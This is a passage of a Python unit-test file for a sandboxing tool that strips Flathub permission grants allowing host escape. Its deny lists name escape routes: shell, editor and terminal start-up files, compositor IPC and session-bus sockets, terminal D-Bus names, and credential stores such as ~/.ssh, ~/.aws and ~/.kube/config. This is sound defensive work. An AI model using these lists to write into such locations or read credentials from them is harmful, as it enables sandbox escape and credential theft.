                tilde = C.escape_filesystem_reason("~/" + rel, mode)
                for home in homes:
                    engine = home.rsplit("/", 1)[1] in engines
                    self.assertEqual(
                        C.escape_filesystem_reason(f"{home}/{rel}", mode) is not None,
                        engine or tilde is not None,
                        (home, rel, mode),
                    )

    def test_escape_grants_kept(self):
        # writable grants the filter keeps although another program may run
        # code from there: below any other sandboxed app's data directory,
        # and the `kept` locations of host-exec-locations.json
        def kept(*filesystems, app="org.example.App"):
            ctx = C.flathub_base_context({"context": {"filesystems": list(filesystems)}}, [])
            return C.escape_grants_kept(ctx, app)

        for fs in (
            "~/.var/app/net.lutris.Lutris/data/lutris/runners",
            "~/.var/app/com.valvesoftware.Steam/data/Steam/compatibilitytools.d",
            "~/.var/app/org.example.App2/data/x",
            "~/.var/cli/agent/projects",
            "/home/alice/.var/app/net.lutris.Lutris/data/lutris",
            "~/snap/firefox/common/.mozilla/firefox",
            "~/.snap/data/steam",
            "~/.kube",
            "~/.kube/config",
            "~/.aws",
            "~/.azure",
            "~/.minikube",
            "~/.wine",
            "/home/alice/.wine",
            "xdg-config/espanso",
            "~/.config/espanso",
            "~/.config/gcloud",
            "xdg-config/gcloud",
            "xdg-data/umu",
            # whole home directories and their base directories by an
            # absolute path, which 4.2 does not know
            "/home/alice",
            "/home/alice/.config",
            "/home/alice/.local",
            "/var/home/alice/.local/share",
            "/root",
            "/home",
            "/var/home",
            "/var",
        ):
            self.assertEqual(kept(fs), [fs])
            self.assertEqual(kept(fs + ":create"), [fs])
            self.assertEqual(kept(fs + ":ro"), [], fs)
        # the app's own data directory, other data, and what the filter
        # drops or 4.2 reports
        self.assertEqual(
            kept(
                "~/.var/app/org.example.App/config/x",
                "~/.kubex",
                "~/snapshots",
                "xdg-data/umux",
                "xdg-documents",
                "/home/alice/Documents",
                "/srv",
                "/var/lib/x",
                "~/.var/app/org.mozilla.firefox",
                "~/.bashrc",
                "home",
                "xdg-config",
                "~/.config",
                "~/.local",
            ),
            [],
        )

    def test_escape_grants_code_run_by_unsandboxed_programs(self):
        # configuration that editors, terminals, multiplexers, file managers
        # and interpreters run as code: flatnix leaves those programs
        # unsandboxed (lib/data/excludes.json) or they are command-line tools
        # it never wraps, so what is written there runs on the host
        for fs in (
            "xdg-config/nvim",
            "~/.config/nvim/init.lua",
            "xdg-config/vim",
            "~/.vimrc",
            "~/.vim",
            "~/.vim/plugin",
            "~/.gvimrc",
            "~/.emacs",
            "~/.emacs.d",
            "~/.emacs.d/init.el",
            "xdg-config/emacs",
            "~/.doom.d",
            "~/.spacemacs",
            "xdg-config/kak",
            "xdg-config/micro",
            "~/.vscode",
            "~/.vscode/extensions",
            "~/.vscode-oss",
            "~/.tmux.conf",
            "xdg-config/tmux",
            "~/.screenrc",
            "xdg-config/kitty",
            "xdg-config/alacritty",
            "xdg-config/foot",
            "xdg-config/wezterm",
            "~/.wezterm.lua",
            "xdg-config/ghostty",
            "xdg-data/konsole",
            "xdg-config/xfce4",
            "xdg-config/Thunar",
            "xdg-config/ranger",
            "xdg-config/mc",
            "xdg-config/kglobalshortcutsrc",
            "xdg-config/dunst",
            "xdg-config/mako",
            "xdg-config/waybar",
            "xdg-config/nushell",
            "xdg-config/direnv",
            "~/.gdbinit",
            "~/.local/lib",
            "~/.local/lib/python3.12/site-packages",
            "~/.cargo",
            "~/.cargo/bin",
            "~/.npmrc",
            "~/.xbindkeysrc",
            # the editors and IDEs lib/data/excludes.json leaves unsandboxed:
            # tasks, language-server commands, plugins and JVM options
            "xdg-config/Code",
            "xdg-config/Code/User/tasks.json",
            "xdg-config/Code - OSS",
            "xdg-config/VSCodium",
            "xdg-config/Cursor",
            "~/.cursor",
            "~/.cursor/extensions",
            "xdg-config/zed",
            "xdg-config/zed/settings.json",
            "xdg-data/zed",
            "xdg-config/helix",
            "xdg-config/helix/languages.toml",
            "xdg-config/sublime-text",
            "xdg-config/sublime-text/Packages/User",
            "xdg-config/sublime-text-3",
            "xdg-config/JetBrains",
            "xdg-config/JetBrains/IntelliJIdea2024.3/idea64.vmoptions",
            "xdg-config/Google/AndroidStudio2024.2",
            "xdg-config/lapce-stable",
            "xdg-data/lapce-stable",
            # more terminals, file managers and shell start-up files
            "xdg-config/rio",
            "xdg-config/contour",
            "xdg-config/terminator",
            "xdg-data/nemo/actions",
            "xdg-data/nemo/scripts",
            "xdg-data/file-manager/actions",
            "xdg-config/caja/scripts",
            "~/.bash_aliases",
            "~/.oh-my-zsh",
            "xdg-config/zsh",
            "xdg-config/starship.toml",
            "~/.ipython",
            "~/.ipython/profile_default/startup",
            "~/.mailcap",
            "xdg-config/containers",
            "~/.xfce4",
            "~/.cinnamon",
        ):
            for mode in (C.MODE_RW, C.MODE_CREATE):
                r = C.escape_filesystem_reason(fs, mode)
                self.assertIsNotNone(r, (fs, mode))
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RO), fs)
        for fs in (
            "xdg-config/nvimx",
            "~/.vimx",
            "~/.emacs.dx",
            "xdg-config/kittyx",
            "~/.local/libx",
            "~/.cargox",
            "xdg-config/Codex",
            "xdg-config/zedx",
            "xdg-config/Google/Other",
        ):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
        dropped = []
        entry = {"context": {"filesystems": ["~/.config/nvim", "~/.emacs.d:create", "~/Music"]}}
        ctx = C.flathub_base_context(entry, dropped)
        self.assertEqual(ctx.profile_permissions()["context"]["filesystems"], ["~/Music"])
        self.assertEqual(
            sorted(d["value"] for d in dropped), ["~/.config/nvim", "~/.emacs.d:create"]
        )

    def test_host_exec_locations_table(self):
        # lib/data/host-exec-locations.json, the curated table behind
        # PERSIST_LOCATIONS: every group names a known base directory and
        # says why; no path is listed twice, none is empty, absolute, a base
        # directory itself or reaches above its base
        self.assertEqual(os.path.basename(C.HOST_EXEC_LOCATIONS_FILE), "host-exec-locations.json")
        with open(C.HOST_EXEC_LOCATIONS_FILE) as f:
            data = json.load(f)
        self.assertTrue(data["description"].strip())
        seen = set()
        for g in data["locations"] + data["kept"]:
            self.assertEqual(set(g), {"base", "why", "paths"}, g)
            self.assertIn(g["base"], ("home", "xdg-config", "xdg-data"), g)
            self.assertTrue(g["why"].strip(), g)
            self.assertTrue(g["paths"], g)
            for p in g["paths"]:
                self.assertTrue(p and not p.startswith("/") and not p.endswith("/"), p)
                self.assertNotIn("..", p.split("/"), p)
                self.assertNotIn("", p.split("/"), p)
                self.assertNotIn((g["base"], p), seen, p)
                seen.add((g["base"], p))
                if g["base"] == "home":
                    self.assertNotIn(p, (".config", ".local", ".local/share", ".var"), p)
        # the module's tables are this file's
        self.assertEqual(
            {
                (b, p)
                for table in (C.PERSIST_LOCATIONS, C.KEPT_LOCATIONS)
                for b, ps in table.items()
                for p in ps
            },
            seen,
        )

    def test_escape_grants_compositor_ipc(self):
        # a compositor's IPC socket starts host programs on request
        # (Hyprland's dispatch exec, sway's exec, niri's spawn); connect()
        # works through a read-only bind, so every mode counts
        for fs in (
            "xdg-run/hypr",
            "xdg-run/hypr/0123abcd/.socket.sock",
            "/run/user/1000/hypr",
            "/var/run/user/1000/hypr",
            "/run/user/1000//hypr/x",
            "xdg-run/sway-ipc.1000.42.sock",
            "/run/user/1000/sway-ipc.1000.42.sock",
            "xdg-run/niri.wayland-1.9.sock",
            "/run/user/1000/niri.wayland-1.9.sock",
            "xdg-run/i3",
            "xdg-run/i3/ipc-socket.1234",
            "/run/user/1000/i3/ipc-socket.1234",
        ):
            for mode in (C.MODE_RO, C.MODE_RW, C.MODE_CREATE):
                r = C.escape_filesystem_reason(fs, mode)
                self.assertIsNotNone(r, (fs, mode))
                self.assertIn("compositor IPC socket", r, fs)
                self.assertTrue(C.compositor_ipc_filesystem(fs), fs)
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_NONE), fs)
        for fs in (
            "xdg-run/hyprpaper",
            "xdg-run/hyprland-share",
            "xdg-run/hyprx",
            "xdg-run/swayidle",
            "xdg-run/sway-ipc",
            "xdg-run/niri",
            "xdg-run/i3status",
            "xdg-run/i3x",
            "xdg-run/pipewire-0",
            "xdg-run/gvfsd",
            "xdg-config/hypr:ro",
            "~/hypr",
        ):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RO), fs)
            self.assertFalse(C.compositor_ipc_filesystem(fs), fs)
        # the systemd user manager under /var/run, as under /run
        self.assertIsNotNone(C.escape_filesystem_reason("/var/run/user/1000/systemd", C.MODE_RO))
        # dropped from the Flathub layer with a reason; Flathub's other
        # runtime-directory grants stay
        dropped = []
        entry = {
            "context": {
                "filesystems": ["xdg-run/hypr:ro", "/run/user/1000/hypr", "xdg-run/pipewire-0"]
            }
        }
        ctx = C.flathub_base_context(entry, dropped)
        self.assertEqual(
            ctx.profile_permissions()["context"]["filesystems"], ["xdg-run/pipewire-0"]
        )
        self.assertEqual(
            sorted(d["value"] for d in dropped), ["/run/user/1000/hypr", "xdg-run/hypr:ro"]
        )
        for d in dropped:
            self.assertTrue(d["reason"].startswith("host-escape grant"), d)
            self.assertIn("compositor IPC socket", d["reason"], d)

    def test_escape_grants_file_managers_and_terminals(self):
        # file managers whose D-Bus API runs programs or copies files
        # anywhere in the home directory, and terminals whose D-Bus API
        # runs commands: a talk or own grant of the name, of a name below
        # it, or a wildcard over it is dropped like a shell's
        names = (
            "org.gnome.Nautilus",
            "org.Nemo",
            "org.xfce.Thunar",
            "org.xfce.FileManager",
            "org.gnome.Terminal",
            "org.kde.konsole",
            "org.kde.yakuake",
            "org.gnome.Ptyxis",
            "org.gnome.Console",
            "org.xfce.Terminal5",
            "org.guake3.RemoteControl",
            "com.gexperts.Tilix",
            "net.tenshu.Terminator2",
            "io.elementary.terminal",
            # apps that embed Konsole's KPart (its sessions' runCommand)
            "org.kde.dolphin",
            "org.kde.kate",
        )
        for n in names:
            self.assertIn(n, C.ESCAPE_BUS_NAMES, n)
            for grant in (n, n + ".*", n + ".Devel"):
                for pol in ("talk", "own"):
                    ctx = C.Context()
                    ctx.session_bus[grant] = pol
                    dropped = []
                    C.strip_escape_grants(ctx, dropped)
                    self.assertEqual(ctx.session_bus, {}, (grant, pol))
                    self.assertEqual([d["value"] for d in dropped], [f"{grant}={pol}"])
        # KDBusService::Multiple instance names (<name>-<pid>): Konsole's
        # default
        # and Terminator's per-display name <name><MD5 hex of the display>
        md5 = "0123456789abcdef" * 2
        for grant in (
            "org.kde.konsole-1234",
            "org.kde.konsole-1234.*",
            "org.kde.yakuake-7",
            "org.kde.dolphin-42",
            "org.kde.kate-42.*",
            "net.tenshu.Terminator2" + md5,
            "net.tenshu.Terminator2" + md5 + ".*",
        ):
            ctx = C.Context()
            ctx.session_bus[grant] = "talk"
            C.strip_escape_grants(ctx, [])
            self.assertEqual(ctx.session_bus, {}, grant)
        # the shared FileManager1 name is narrowed by the launcher, not
        # dropped; IBus's session-bus name only marks the daemon's lifetime
        # (its API is on its own bus); names that merely share a prefix stay
        for keep in (
            "org.freedesktop.FileManager1",
            "org.freedesktop.IBus",
            "org.kde.konsolex",
            "org.kde.konsole-x",
            "org.kde.konsole-",
            "org.gnome.NautilusPreviewer",
            "org.xfce.Terminal",
            "net.tenshu.Terminator2" + md5[:-1],
            "net.tenshu.Terminator2" + md5.upper(),
            "org.kde.katepart",
            "io.elementary.terminalx",
        ):
            ctx = C.Context()
            ctx.session_bus[keep] = "talk"
            C.strip_escape_grants(ctx, [])
            self.assertEqual(ctx.session_bus, {keep: "talk"}, keep)

    def test_escape_grants_raw_sockets(self):
        # a filesystem grant of the session bus's, the compositor's or the
        # accessibility bus's socket reaches it without the proxy or the
        # Wayland security context: the same as --socket=session-bus,
        # dropped in every mode (connect() works on a read-only bind)
        for fs in (
            "xdg-run/bus",
            "/run/user/1000/bus",
            "/var/run/user/1000/bus",
            "/run/user/1000//bus",
            "xdg-run/wayland-0",
            "xdg-run/wayland-1",
            "xdg-run/wayland-0.lock",
            "/run/user/1000/wayland-0",
            "xdg-run/at-spi",
            "xdg-run/at-spi/bus_0",
            "/run/user/1000/at-spi/bus",
        ):
            for mode in (C.MODE_RO, C.MODE_RW, C.MODE_CREATE):
                r = C.escape_filesystem_reason(fs, mode)
                self.assertIsNotNone(r, (fs, mode))
                self.assertIn("socket", r, fs)
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_NONE), fs)
        for fs in (
            "xdg-run/pipewire-0",
            "xdg-run/busy",
            "xdg-run/bus-x",
            "xdg-run/waylandx",
            "xdg-run/at-spi2",
            "xdg-run/gvfs",
            "xdg-run/doc",
            "xdg-config/wayland-0",
            "~/bus",
        ):
            self.assertIsNone(C.escape_filesystem_reason(fs, C.MODE_RW), fs)
        dropped = []
        entry = {
            "context": {"filesystems": ["xdg-run/at-spi", "xdg-run/bus:ro", "xdg-run/pipewire-0"]}
        }
        ctx = C.flathub_base_context(entry, dropped)
        self.assertEqual(
            ctx.profile_permissions()["context"]["filesystems"], ["xdg-run/pipewire-0"]
        )
        self.assertEqual(sorted(d["value"] for d in dropped), ["xdg-run/at-spi", "xdg-run/bus:ro"])
        for d in dropped:
            self.assertTrue(d["reason"].startswith("host-escape grant"), d)

    def test_own_grants_of_portal_and_a11y_names_refused(self):
        # an app that owns a portal's, a portal backend's or the
        # accessibility bus launcher's name answers in its place: the
        # launcher asks org.freedesktop.portal.Documents for the mount it
        # binds and org.a11y.Bus for the bus it proxies
        for grant in (
            "org.freedesktop.portal.Documents",
            "org.freedesktop.portal.Desktop",
            "org.freedesktop.portal.*",
            "org.freedesktop.portal.Foo.Bar",
            "org.freedesktop.impl.portal.desktop.gtk",
            "org.freedesktop.impl.portal.*",
            "org.freedesktop.impl.*",
            "org.freedesktop.*",
            "org.a11y.Bus",
            "org.a11y.*",
        ):
            self.assertIsNotNone(C.refused_own_name_reason(grant), grant)
            with self.assertRaises(C.ContextError, msg=grant):
                C.parse_finish_args([f"--own-name={grant}"])
            # talk is not refused (the proxy and the portal options decide)
            C.parse_finish_args([f"--talk-name={grant}"])
            # dropped from the Flathub layer
            dropped = []
            ctx = C.flathub_base_context({"context": {}}, dropped)
            ctx.session_bus[grant] = "own"
            C.strip_escape_grants(ctx, dropped)
            self.assertNotIn(grant, ctx.session_bus)
            self.assertEqual([d["value"] for d in dropped], [f"{grant}=own"])
        for grant in (
            "org.freedesktop.portalx",
            "org.freedesktop.FileManager1",
            "org.a11y.BusX",
            "org.a11y.atspi.Registry",
            "org.mpris.MediaPlayer2.x",
            "org.example.App.*",
        ):
            self.assertIsNone(C.refused_own_name_reason(grant), grant)
            C.parse_finish_args([f"--own-name={grant}"])

    # Host locations whose contents a host program runs or loads without the
    # user running anything from them (an independent list: the test of the
    # filter over the whole database). `xdg-config/` and `xdg-data/` also
    # stand for `~/.config/` and `~/.local/share/`.
    AUTO_EXEC = (
        "xdg-config/autostart",
        "xdg-config/systemd",
        "xdg-config/environment.d",
        "xdg-config/gtk-3.0",
        "xdg-config/dconf",
        "xdg-config/sway",
        "xdg-config/git",
        "xdg-config/gnupg",
        "xdg-config/openxr",
        "xdg-config/openvr",
        "xdg-config/MangoHud",
        "xdg-config/pipewire",
        "xdg-config/wireplumber",
        "xdg-config/pulse",
        "xdg-config/chromium",
        "xdg-config/google-chrome",
        "xdg-config/BraveSoftware",
        "xdg-config/microsoft-edge",
        "xdg-config/vivaldi",
        "xdg-config/opera",
        "xdg-config/mozilla",
        "xdg-data/applications",
        "xdg-data/systemd",
        "xdg-data/dbus-1",
        "xdg-data/gnome-shell",
        "xdg-data/nautilus-python",
        "xdg-data/bash-completion",
        "xdg-data/flatpak",
        "~/.local/bin",
        "~/.ssh",
        "~/.gnupg",
        "~/.gitconfig",
        "~/.mozilla",
        "~/.bashrc",
        "~/.profile",
        "~/.kshrc",
        "~/.zshrc",
        "~/bin",
        # editors, terminals and toolchains flatnix leaves unsandboxed
        "xdg-config/nvim",
        "xdg-config/emacs",
        "xdg-config/kitty",
        "xdg-config/alacritty",
        "~/.vim",
        "~/.vimrc",
        "~/.emacs",
        "~/.emacs.d",
        "~/.tmux.conf",
        "~/.local/lib",
        "~/.cargo",
        "xdg-config/Code",
        "xdg-config/VSCodium",
        "xdg-config/zed",
        "xdg-config/helix",
        "xdg-config/sublime-text",
        "xdg-config/JetBrains",
        "~/.cinnamon",
        "~/.pulse",
        "~/.cups",
        "xdg-config/nix",
        "xdg-config/nixpkgs",
        "~/.nix-profile",
        "~/.local/state/nix",
    )
    STEAM_ROOTS = ("xdg-data/Steam", "~/.steam", "~/.steam/steam", "~/.steam/root")
    # Flatpak Steam's data directory, where flatnix's Steam keeps its client
    STEAM_APP_DIR = "~/.var/app/com.valvesoftware.Steam"

    def test_escape_grants_whole_database(self):
        # no writable Flathub grant of an auto-executed location survives
        if not os.path.exists(FULLDB):
            self.skipTest(f"no database at {FULLDB}")
        with open(FULLDB) as f:
            db = json.load(f)

        def spellings(fs):
            for a, b in (("~/.config/", "xdg-config/"), ("~/.local/share/", "xdg-data/")):
                if (fs + "/").startswith(a):
                    fs = b + fs[len(a) :]
            return fs.rstrip("/")

        def auto_exec(fs):
            fs = spellings(fs)
            # all apps' data directories, one whole, or Steam's client in
            # Steam's (and the directories above it)
            parts = fs.split("/")
            if parts[:2] == ["~", ".var"] and (len(parts) <= 4 or parts[2] != "app"):
                return len(parts) <= 4
            if (fs + "/").startswith(self.STEAM_APP_DIR + "/"):
                inner = fs[len(self.STEAM_APP_DIR) :].strip("/")
                return any(
                    inner == r or r.startswith(inner + "/")
                    for r in ("data/Steam", ".local/share/Steam", ".steam/steam", ".steam/root")
                )
            if fs in self.STEAM_ROOTS or "NativeMessagingHosts" in fs.split("/"):
                return True
            # one of the Steam client's own directories
            if any(
                fs.startswith(f"{r}/{c}")
                for r in self.STEAM_ROOTS
                for c in ("ubuntu12_", "steam.sh", "package", "linux32", "linux64")
            ):
                return True
            if "native-messaging-hosts" in fs.split("/"):
                return True
            return any(
                fs == p or fs.startswith(p + "/") or p.startswith(fs + "/") for p in self.AUTO_EXEC
            )

        def compositor_ipc(fs):
            # an independent spelling of the compositor IPC sockets: any
            # mode, read-only included
            fs = fs.replace("/var/run/", "/run/")
            rest = None
            if fs.startswith("xdg-run/"):
                rest = fs[len("xdg-run/") :]
            elif fs.startswith("/run/user/"):
                parts = fs.split("/", 4)
                rest = parts[4] if len(parts) > 4 and parts[3].isdigit() else None
            if rest is None:
                return False
            return rest == "hypr" or rest.startswith(("hypr/", "sway-ipc.", "niri."))

        survivors = {}
        ipc_survivors = {}
        ipc_dropped = set()
        noted = set()
        checked = 0
        for app, entry in db.items():
            for e in [C.entry_for_arch(entry, a) for a in ("x86_64", "aarch64")]:
                dropped = []
                ctx = C.strip_escape_grants(C.load_db_entry(e, dropped), dropped)
                if C.escape_grants_kept(ctx, app):
                    noted.add(app)
                for d in dropped:
                    if d["kind"] == "filesystem" and compositor_ipc(d["value"].split(":")[0]):
                        ipc_dropped.add(app)
                for fs, mode in ctx.filesystems.items():
                    if mode != C.MODE_NONE and compositor_ipc(fs):
                        ipc_survivors.setdefault(C.unparse_filesystem_flags(fs, mode), []).append(
                            app
                        )
                    if mode in (C.MODE_RO, C.MODE_NONE):
                        continue
                    checked += 1
                    if auto_exec(fs) and fs not in C.BROAD_FILESYSTEMS:
                        survivors.setdefault(C.unparse_filesystem_flags(fs, mode), []).append(app)
        self.assertGreater(checked, 1000)
        self.assertEqual(survivors, {})
        # no compositor IPC socket survives, read-only ones included; the
        # snapshot has Flathub apps that grant one (Hyprland's)
        self.assertEqual(ipc_survivors, {})
        self.assertGreaterEqual(len(ipc_dropped), 1)
        # the report's NOTE for the kept grants is worth reading only while
        # few apps get it: under 2 % of the database
        self.assertGreater(len(noted), 0)
        self.assertLess(len(noted), len(db) // 50)

    def test_escape_grants_keep_tray_names(self):
        # a dropped org.kde.*=own also took the tray names it covers: Zoom
        # (only org.kde.*=own) lost the watcher, Avalonia apps crash on the
        # refused org.kde.StatusNotifierItem-<pid>-<n>
        if not os.path.exists(FULLDB):
            self.skipTest(f"no database at {FULLDB}")
        with open(FULLDB) as f:
            db = json.load(f)
        items = {f"org.kde.StatusNotifierItem-2-{n}": "own" for n in range(1, 5)}
        for app in ("us.zoom.Zoom", "me.timschneeberger.GalaxyBudsClient"):
            dropped = []
            ctx = C.flathub_base_context(C.entry_for_arch(db[app], "x86_64"), dropped)
            kde = {k: v for k, v in ctx.session_bus.items() if k.startswith("org.kde.")}
            self.assertEqual(kde, {"org.kde.StatusNotifierWatcher": "talk", **items}, app)
            self.assertIn("org.kde.*=own", [d["value"] for d in dropped], app)
            kept = [d.get("kept") for d in dropped if d["value"] == "org.kde.*=own"]
            self.assertEqual(
                kept, [["org.kde.StatusNotifierWatcher=talk"] + [f"{k}=own" for k in items]]
            )
        # talk does not imply own: only the watcher
        dropped = []
        ctx = C.flathub_base_context(
            C.entry_for_arch(db["io.github.nyre221.kiview"], "x86_64"), dropped
        )
        self.assertNotIn("org.kde.*", ctx.session_bus)
        self.assertEqual(ctx.session_bus.get("org.kde.StatusNotifierWatcher"), "talk")
        self.assertFalse(any(k.startswith("org.kde.StatusNotifierItem") for k in ctx.session_bus))
        # an exact escape name or a wildcard that does not cover the tray
        # keeps nothing
        ctx = C.Context()
        ctx.session_bus.update({"org.kde.KWin": "own", "org.gnome.Shell.*": "own"})
        dropped = []
        C.strip_escape_grants(ctx, dropped)
        self.assertEqual(ctx.session_bus, {})
        self.assertEqual([d.get("kept") for d in dropped], [None, None])
        # a kept name never lowers a grant the entry already has
        ctx = C.Context()
        ctx.session_bus.update({"org.kde.*": "talk", "org.kde.StatusNotifierWatcher": "own"})
        C.strip_escape_grants(ctx, [])
        self.assertEqual(ctx.session_bus, {"org.kde.StatusNotifierWatcher": "own"})
        # none of the kept names is itself an escape name
        for n in items:
            self.assertFalse(any(C._bus_name_covers(n, e) for e in C.ESCAPE_BUS_NAMES))

    def test_schema_names(self):
        """The permissions, conditions, bus policies and filesystems that the
        profile schema spells out are the ones the builder knows. The
        launcher's unit test `schema_names` compares all but the bus policies
        with its own, so a name that only one of the two knows fails here or
        there."""
        with open(SCHEMA) as f:
            defs = json.load(f)["$defs"]
        ctx = defs["context"]["properties"]

        def same(what, schema, names, file="lib/mkprofile/flatnix_mkprofile/context.py"):
            diff = sorted(set(schema) ^ set(names))
            self.assertEqual(
                diff, [], f"{what}: only in one of launcher/profile.schema.json and {file}"
            )

        for key, names in (
            ("shared", C.SHARES),
            ("sockets", C.SOCKETS),
            ("devices", C.DEVICES),
            ("features", C.FEATURES),
        ):
            plain, cond_name, cond = re.findall(r"\(([^()]+)\)", ctx[key]["items"]["pattern"])
            same(key, plain.split("|"), names)
            same(key + " (if:)", cond_name.split("|"), names)
            same(key + " (condition)", cond.split("|"), C.CONDITIONS)
        cond = re.findall(r"\(([^()]+)\)", defs["condition"]["pattern"])[0]
        same("condition", cond.split("|"), C.CONDITIONS)
        same("busPolicy", ["none", *defs["busPolicy"]["additionalProperties"]["enum"]], C.POLICIES)
        fs = ctx["filesystems"]["items"]
        special, xdg = re.match(r"\^!\?\(([a-z|-]+)\|xdg-\(([a-z|-]+)\)", fs["pattern"]).groups()
        same("filesystems", special.split("|"), C.SPECIAL_FILESYSTEMS)
        xdg_dirs = C.XDG_USER_DIR_PREFIXES + C.XDG_DIR_PREFIXES + ["xdg-run"]
        same("filesystems (xdg-*)", ["xdg-" + x for x in xdg.split("|")], xdg_dirs)
        refused = re.match(r"\^!\?xdg-run/\(([^()]+)\)", fs["not"]["pattern"]).group(1)
        refused = refused.replace("\\", "").split("|")
        same("refused xdg-run", refused, C.REFUSED_XDG_RUN, "lib/data/shared-lists.json")

    def test_dropped_entries_fit_the_profile_schema(self):
        # every match.dropped entry the Flathub layer gives, for every app of
        # the database, is one the launcher reads: the schema's item is a
        # closed object (additionalProperties false, like the launcher's
        # deny_unknown_fields), so a key the builder adds there and the
        # reader does not know makes the profile unusable (`kept` of a
        # dropped tray wildcard did, for every app with org.kde.*=own)
        if not os.path.exists(FULLDB):
            self.skipTest(f"no database at {FULLDB}")
        with open(SCHEMA) as f:
            item = json.load(f)["$defs"]["match"]["properties"]["dropped"]["items"]
        self.assertIs(item.get("additionalProperties"), False)
        props = item["properties"]
        with open(FULLDB) as f:
            db = json.load(f)
        bad = {}
        seen = set()
        for app, entry in db.items():
            for a in ("x86_64", "aarch64"):
                dropped = []
                C.flathub_base_context(C.entry_for_arch(entry, a), dropped)
                for d in dropped:
                    seen.update(d)
                    errs = [f"unknown key {k}" for k in d if k not in props]
                    errs += [f"no {k}" for k in item["required"] if k not in d]
                    if d.get("kind") not in props["kind"]["enum"]:
                        errs.append(f"kind {d.get('kind')!r}")
                    for k, v in d.items():
                        t = props.get(k, {}).get("type")
                        if t == "string" and not isinstance(v, str):
                            errs.append(f"{k} not a string")
                        if t == "array" and not (
                            isinstance(v, list) and all(isinstance(x, str) for x in v)
                        ):
                            errs.append(f"{k} not an array of strings")
                    if errs:
                        bad.setdefault(app, set()).update(errs)
        self.assertEqual(bad, {})
        # the snapshot has apps whose dropped tray wildcard keeps names
        self.assertIn("kept", seen)

    def test_arch_overrides(self):
        e = C.entry_for_arch(self.db["org.example.Good"], "aarch64")
        self.assertNotIn("dconf", e)
        self.assertEqual(e["command"], "good-arm")


class Resolution(unittest.TestCase):
    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )

    def r(self, **kw):
        args = dict(
            override_id=None,
            metainfo_cands=[],
            desktop_ids=[],
            alias_keys=[],
            heuristic_names=[],
            homepage=None,
            pname="pkg",
        )
        args.update(kw)
        return A.resolve(self.db, **args)

    def test_steps(self):
        self.assertEqual(self.r(override_id="org.not.InDb")["method"], "override")
        self.assertFalse(self.r(override_id="org.not.InDb")["matched"])
        self.assertEqual(
            self.r(metainfo_cands=[("metainfo", "good-legacy")])["appId"], "org.example.Good"
        )
        # prefix matches are candidates only (never adopted)
        res = self.r(desktop_ids=["org.example.Office.writer.desktop"])
        self.assertEqual(
            (res["appId"], res["method"], res["matched"]),
            ("org.example.Office.writer", "own-id", False),
        )
        self.assertEqual(res["heuristicCandidates"], ["org.example.Office"])
        res = self.r(metainfo_cands=[("metainfo", "org.example.Office.foo")])
        self.assertEqual((res["method"], res["matched"]), ("own-id", False))
        # a package that ships the old ID keeps it (EolRebaseIdentity)
        res = self.r(desktop_ids=["org.example.Old.desktop"])
        self.assertEqual(
            (res["appId"], res["eolRebasedFrom"], res["eolRebaseNotFollowed"]),
            ("org.example.Old", None, "org.example.New"),
        )
        # a package that ships the new ID and declares the old one: a rename
        res = self.r(
            metainfo_cands=[("metainfo", "org.example.New"), ("replaces", "org.example.Old")]
        )
        self.assertEqual(
            (res["appId"], res["eolRebasedFrom"]), ("org.example.New", "org.example.Old")
        )
        self.db.aliases = {"byPname": {"pkg": "org.example.Office"}}
        self.assertEqual(self.r(alias_keys=[("byPname", "pkg")])["method"], "alias")
        # a unique heuristic hit is only a candidate: strict, synthesized id
        res = self.r(heuristic_names=["zapper"])
        self.assertEqual(
            (res["appId"], res["method"], res["matched"]), ("org.flatnix.pkg", "synthesized", False)
        )
        self.assertEqual(res["heuristicCandidates"], ["com.unique.Zapper"])
        res = self.r(heuristic_names=["viewer", "viewer2"])
        self.assertEqual(res["method"], "synthesized")
        self.assertEqual(sorted(res["heuristicCandidates"]), ["org.one.Viewer", "org.two.Viewer"])
        res = self.r(homepage="http://www.Good.example.org")
        self.assertEqual((res["appId"], res["matched"]), ("org.flatnix.pkg", False))
        self.assertEqual(res["heuristicCandidates"], ["org.example.Good"])
        res = self.r(desktop_ids=["io.example.Unknown.desktop"])
        self.assertEqual(
            (res["appId"], res["method"], res["matched"]), ("io.example.Unknown", "own-id", False)
        )
        self.assertEqual(self.r(pname="7zip+gui")["appId"], "org.flatnix._7zip_gui")
        self.assertEqual(A.sanitize_pname(""), "org.flatnix.app")

    def test_corroboration(self):
        # flatnix: a desktop/metainfo ID match is adopted only when the
        # package's program names agree with the Flathub app: a package
        # shipping another app's desktop ID must not get its identity and
        # grants.
        good = dict(desktop_ids=["org.example.Good.desktop"])
        res = self.r(program_names=["good-app", "pkg"], **good)
        self.assertEqual((res["appId"], res["method"]), ("org.example.Good", "desktop-id"))
        # makeWrapper's .x-wrapped, launcher suffixes and the last ID component
        self.assertTrue(self.r(program_names=[".good-app-wrapped"], **good)["matched"])
        self.assertTrue(self.db.corroborated("org.example.Good", ["Good"]))
        self.assertTrue(self.db.corroborated("com.unique.Zapper", ["zapper"]))  # byBinary
        self.assertFalse(self.db.corroborated("org.example.Good", ["evil", "pkg"]))
        # uncorroborated: a candidate only, and the Flathub ID is not taken
        # as the package's own ID either
        res = self.r(program_names=["evil"], pname="evil", **good)
        self.assertEqual(
            (res["appId"], res["method"], res["matched"]),
            ("org.flatnix.evil", "synthesized", False),
        )
        self.assertIn("org.example.Good", res["heuristicCandidates"])
        res = self.r(
            program_names=["evil"], metainfo_cands=[("metainfo", "org.example.Good")], pname="e"
        )
        self.assertEqual((res["appId"], res["method"]), ("org.flatnix.e", "synthesized"))
        # IDs known only from the desktop-ID index count as Flathub IDs too
        self.assertTrue(self.db.known_flathub_id("good-legacy"))
        self.assertFalse(self.db.known_flathub_id("io.example.Unknown"))
        res = self.r(program_names=["x"], desktop_ids=["io.example.Unknown.desktop"])
        self.assertEqual(res["method"], "own-id")

    def test_corroboration_homepage_and_spelling(self):
        good = dict(desktop_ids=["org.example.Good.desktop"])
        # the package's meta.homepage is the Flathub app's: with the app's
        # own ID in the package, two signals agree
